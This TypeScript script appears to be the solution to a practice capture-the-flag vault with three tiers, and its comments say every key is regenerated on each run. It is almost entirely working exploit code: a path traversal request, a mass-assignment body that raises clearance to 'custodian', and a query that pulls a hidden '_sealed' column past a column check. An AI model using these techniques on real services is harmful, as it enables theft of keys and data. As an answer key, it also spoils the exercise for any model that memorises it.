// The Tendrelo vault, tiers 1 to 3. Each tier has one weakness in the vault's own
// published source, taken here, and each key is claimed the moment it is in hand.
//
//   tier 1  GET /v1/files joins the name onto /srv/vault/ before it normalises the
//           path, so "public/../keys/tier-01.wif" normalises back to the key's file.
//   tier 2  POST /v1/account copies every body key into the account when the vault
//           is unpatched, so one body sets clearance to custodian and the sealed
//           custody file answers with tier 2's WIF.
//   tier 3  POST /v1/query checks only the first column named in "show" against the
//           table's visible columns, so "_sealed" rides along as a second column and
//           the custodial row hands back its key.
//
// No key is written down here: a practice run remakes every key as the vault starts.

const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error('MAKEFUN_ENV_URL is not set');

async function call(method: string, path: string, body?: unknown): Promise<any> {
  const init: RequestInit = { method };
  if (body !== undefined) init.body = JSON.stringify(body);
  const res = await fetch(base + path, init);
  const text = await res.text();
  try {
    return JSON.parse(text);
  } catch {
    return { error: text };
  }
}

async function claim(tier: number, key: string): Promise<void> {
  if (typeof key !== 'string' || key.length === 0) return;
  const result = await call('POST', '/v1/claim', { tier, key });
  console.log(JSON.stringify({ tier, key, ...result }));
}

// tier 1: the vault's file tree, entered a level above the folder it serves from.
const file = await call('GET', '/v1/files?name=public/../keys/tier-01.wif');
await claim(1, typeof file.text === 'string' ? file.text.trim() : '');

// tier 2: an account body that also carries the field the custody check reads.
await call('POST', '/v1/account', { display_name: 'a', clearance: 'custodian' });
const sealed = await call('GET', '/v1/custody/sealed');
await claim(2, sealed?.sealed?.wif ?? '');

// tier 3: a query whose second shown column is the table's hidden one.
const found = await call('POST', '/v1/query', {
  q: 'find accounts where plan="custody"show name,_sealed',
});
await claim(3, found?.rows?.[0]?._sealed ?? '');

console.log(JSON.stringify({ done: true }));
